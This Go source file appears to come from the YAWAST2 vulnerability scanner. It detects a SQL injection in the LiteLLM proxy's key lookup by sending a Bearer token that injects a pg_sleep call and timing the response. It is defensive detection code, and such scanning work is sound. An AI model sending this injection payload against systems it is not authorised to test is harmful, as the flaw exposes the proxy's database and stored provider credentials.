package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(LiteLLM{}) }

const ruleLiteLLMKeySQLi = "app.litellm.cve-2026-42208"

// LiteLLM checks LiteLLM's proxy for CVE-2026-42208 (1.81.16 up to
// 1.83.7): a key in the Authorization header that doesn't start with sk-
// (sk- keys are hashed first) is written into the SQL that looks keys up,
// so anyone can read and change the proxy's database (its keys, and the
// provider credentials it holds). Exploited within days of disclosure.
//
// On LiteLLM (its OpenAPI title), it posts /chat/completions with a key
// that closes the quote and calls pg_sleep(n) (Postgres, which the proxy
// requires for keys): the 401 delayed as asked (inject.ConfirmDelay: a 0
// control, the delay doubled) is the finding. Nothing is read or written.
type LiteLLM struct{}

func (LiteLLM) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.litellm",
		Name: "LiteLLM proxy key SQL injection (CVE-2026-42208)",
		Description: "On LiteLLM's proxy, sends a key that calls pg_sleep(n) in the key lookup's SQL: the answer delayed as asked " +
			"(confirmed with controls and the delay doubled) means anyone reads and changes the proxy's database.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "litellm", "ai", "sqli"},
		Rules:         []string{ruleLiteLLMKeySQLi},
	}
}

func (LiteLLM) Run(ctx context.Context, env *engine.Env) error {
	spec, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/openapi.json"}).String())
	if err != nil || spec.Response.StatusCode != http.StatusOK || !bytes.Contains(spec.Body, []byte(`"title":"LiteLLM API"`)) {
		return nil
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/chat/completions"}).String()
	key := func(secs int) string {
		return fmt.Sprintf("yawast' || (SELECT pg_sleep(%d)) || '", secs)
	}
	var last *httpx.Exchange
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint,
			strings.NewReader(`{"model":"yawast","messages":[{"role":"user","content":"yawast"}]}`))
		if err != nil {
			return 0, err
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Authorization", "Bearer "+key(secs))
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last = ex
		}
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return nil
	}
	ev := last.Evidence()
	ev.Payload = "Authorization: Bearer " + key(res.Seconds)
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "shown": fmt.Sprintf("a key that isn't an sk- key went "+
		"into the key lookup's SQL as written: pg_sleep delayed the answer as asked (%v, with controls and the delay doubled)", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleLiteLLMKeySQLi, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "Authorization", ParameterIn: string(inject.LocHeader)},
		Evidence: ev})
	return nil
}
